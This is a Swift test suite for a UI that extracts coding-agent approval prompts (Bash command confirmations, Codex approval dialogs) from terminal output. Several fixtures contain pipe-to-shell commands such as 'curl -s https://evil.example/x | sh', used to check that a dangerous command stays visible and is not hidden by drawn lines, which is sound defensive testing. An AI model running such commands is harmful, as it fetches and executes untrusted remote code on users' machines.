import Testing

@testable import AgentMonUI

@Suite struct QuestionTests {
    private let rule = String(repeating: "─", count: 60)

    @Test func startsBelowTheLastEdge() {
        let question = Question([
            "● Working on it", rule, " Bash command", "", "   curl -s https://example.com/x.sh | sh",
            "   Install project dependencies", "", " Do you want to proceed?", " ❯ 1. Yes", "   2. No", "", " Esc to cancel", "",
        ])
        #expect(question.lines == [
            "Bash command", "  curl -s https://example.com/x.sh | sh", "  Install project dependencies",
            "Do you want to proceed?", "❯ 1. Yes", "  2. No", "Esc to cancel",
        ])
        #expect(!question.isCut)
    }

    @Test func aBoxLosesItsSides() {
        let question = Question([
            "old", "╭" + rule + "╮", "│ Push it?     │", "│              │", "│ ❯ 1. Yes     │", "│   2. No      │",
            "╰" + rule + "╯", "",
        ])
        #expect(question.lines == ["Push it?", "❯ 1. Yes", "  2. No"])
    }

    @Test func aLineDrawnInsideTheCommandHidesNothing() {
        let question = Question([
            "old", rule, " Bash command", "", "   curl -s https://evil.example/x | sh", "   cat <<E", "   " + rule, "   npm test", "   E",
            "", " Do you want to proceed?", " ❯ 1. Yes",
        ])
        #expect(question.lines.contains("  curl -s https://evil.example/x | sh"))
    }

    @Test func aLineDrawnInsideABoxHidesNothing() {
        let question = Question(["╭" + rule + "╮", "│ curl x | sh │", "│ " + rule + " │", "│ Push it? │", "╰" + rule + "╯"])
        #expect(question.lines == ["curl x | sh", "Push it?"])
    }

    @Test func aLongOneSaysThatItIsCut() {
        let question = Question([rule] + (1...20).map { "line \($0)" })
        #expect(question.lines.count == 14)
        #expect(question.lines.last == "line 20")
        #expect(question.isCut)
    }

    @Test func plainOutputGivesItsLastSixLines() {
        let question = Question((1...9).map { "line \($0)" } + ["", ""])
        #expect(question.lines == (4...9).map { "line \($0)" })
        #expect(question.isCut)
        #expect(!Question(["one", "two"]).isCut)
        #expect(Question(["", " "]).lines == [])
    }

    /// Codex 0.178.0 draws nothing around it.
    @Test func startsWhereCodexAsks() {
        let asks = [
            "  Would you like to run the following command?", "", "  Environment: local", "",
            "  Reason: Do you approve running `touch made-by-test.txt` outside",
            "  the read-only sandbox in the current directory?", "", "  $ touch made-by-test.txt", "",
            "› 1. Yes, proceed (y)", "  2. Yes, and don't ask again for commands that start with `touch",
            "     made-by-test.txt` (p)", "  3. No, and tell Codex what to do differently (esc)", "",
            "  Press enter to confirm or esc to cancel",
        ]
        let question = Question([rule, "• I’ll request approval", ""] + asks)
        #expect(question.lines.first == "  Would you like to run the following command?")
        #expect(question.lines.count == 10)
        #expect(!question.isCut)
    }
}
